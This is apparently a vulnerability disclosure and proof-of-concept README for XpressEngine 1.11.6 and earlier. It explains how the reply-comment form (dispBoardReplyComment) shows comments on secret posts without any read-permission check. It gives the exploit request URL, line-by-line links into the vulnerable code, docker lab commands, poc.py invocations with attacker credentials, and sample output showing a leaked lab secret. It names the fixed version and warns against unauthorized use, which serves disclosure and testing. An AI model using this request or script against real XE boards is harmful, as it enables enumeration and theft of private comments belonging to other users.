# XE 1.x 게시판 답글 폼 → 비밀글의 댓글 열람 (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.11.6 or below |
| Platform | PHP web application (OS independent) |
| Tested On | XE 1.4.5.5 + Board EX 0.9.3 / 1.8.34 / 1.11.6 (vulnerable), 1.11.7 (fixed), PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

댓글 번호 하나로 **남의 비밀글에 달린 댓글**을 열람 가능

| | 내용 | 영향 버전 | 수정 |
|---|---|---|---|
| 답글 폼 | `dispBoardReplyComment`가 답글 대상 댓글을 그대로 출력하면서, 그 댓글이 달린 글을 요청자가 읽을 수 있는지 확인하지 않음 | 코어 게시판 1.11.6 이하, Board EX 0.9.3 | 1.11.7, [`9d463e3`](https://github.com/xpressengine/xe-core/commit/9d463e3b25406877e20a3ab8d52a22b890c277b6) (2026-12-24) |

## Go

```
GET /index.php?mid=<게시판>&act=dispBoardReplyComment&comment_srl=<댓글 번호>
```

1. [`dispBoardReplyComment`는 요청자에게 댓글 쓰기 권한(`write_comment`)이 있는지만 확인](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L875-L881)
2. [`comment_srl`로 댓글을 그대로 로드](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L892-L894)
3. [댓글이 달린 글은 "댓글 허용 여부"를 보려고만 로드. 비밀글인지, 요청자가 그 글을 읽을 수 있는지는 확인하지 않음](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L906-L912)
4. [로드한 댓글을 템플릿에 넘기고](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/board.view.php#L920), [답글 폼 스킨이 본문을 그대로 출력](https://github.com/xpressengine/xe-core/blob/2262efaa5c71712b3af40057a977ebdf55f70b43/modules/board/skins/default/comment_form.html#L7)
5. 글을 직접 열면(`document_srl=...`) 본문과 댓글이 모두 가려지지만, 답글 폼은 다른 경로라 그 확인을 거치지 않음. 댓글 번호는 글·댓글이 함께 쓰는 일련번호라 sequential하게 증가

위 링크는 1.11.6 코드. [Board EX 0.9.3도 같은 구조](https://github.com/jaeheeship/bettershop/blob/01fd687bed7f7c5a9bb55763660f05871a3eb114/xe/modules/bodex/bodex.view.php#L668-L700)


| 버전 | 게시판 | 결과 |
|---|---|---|
| 1.4.5.5 | Board EX 0.9.3 | 댓글 열람 |
| 1.8.34 | 코어 | 댓글 열람 |
| 1.11.6 | 코어 | 댓글 열람 (비로그인으로도 열람) |

## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until all four lines show "XE installed"

# 1.4.5.5 + Board EX (log in with the user id)
python3 poc.py http://127.0.0.1:8211 --comment-srl 900011 --document-srl 900001 --user attacker --password attacker-password
# 1.8.34 / 1.11.6 / 1.11.7 (log in with the email address)
python3 poc.py http://127.0.0.1:8212 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password
python3 poc.py http://127.0.0.1:8213 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password
python3 poc.py http://127.0.0.1:8214 --comment-srl 900011 --document-srl 900001 --user attacker@example.com --password attacker-password   # fixed
# without login
python3 poc.py http://127.0.0.1:8213 --comment-srl 900011

docker compose down -v
```

Example output (1.11.6):

```
[+] Logged in as attacker@example.com
[*] Opening post 900001 directly does not show this comment
[+] The reply form showed comment 900011:
    LAB-SECRET-COMMENT: confirmed. The temporary code is 7391.
```

Example output (1.11.7):

```
[+] Logged in as attacker@example.com
[-] The comment was not shown: 권한이 없습니다. 돌아가기
```

The lab has a board `qna`, a secret post 900001 written by the member `victim`, a comment 900011 on it, and a member `attacker` with no special rights. All of it is made-up data.

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.
The reproduction environment is deliberately vulnerable, outdated software, so do not expose it publicly.
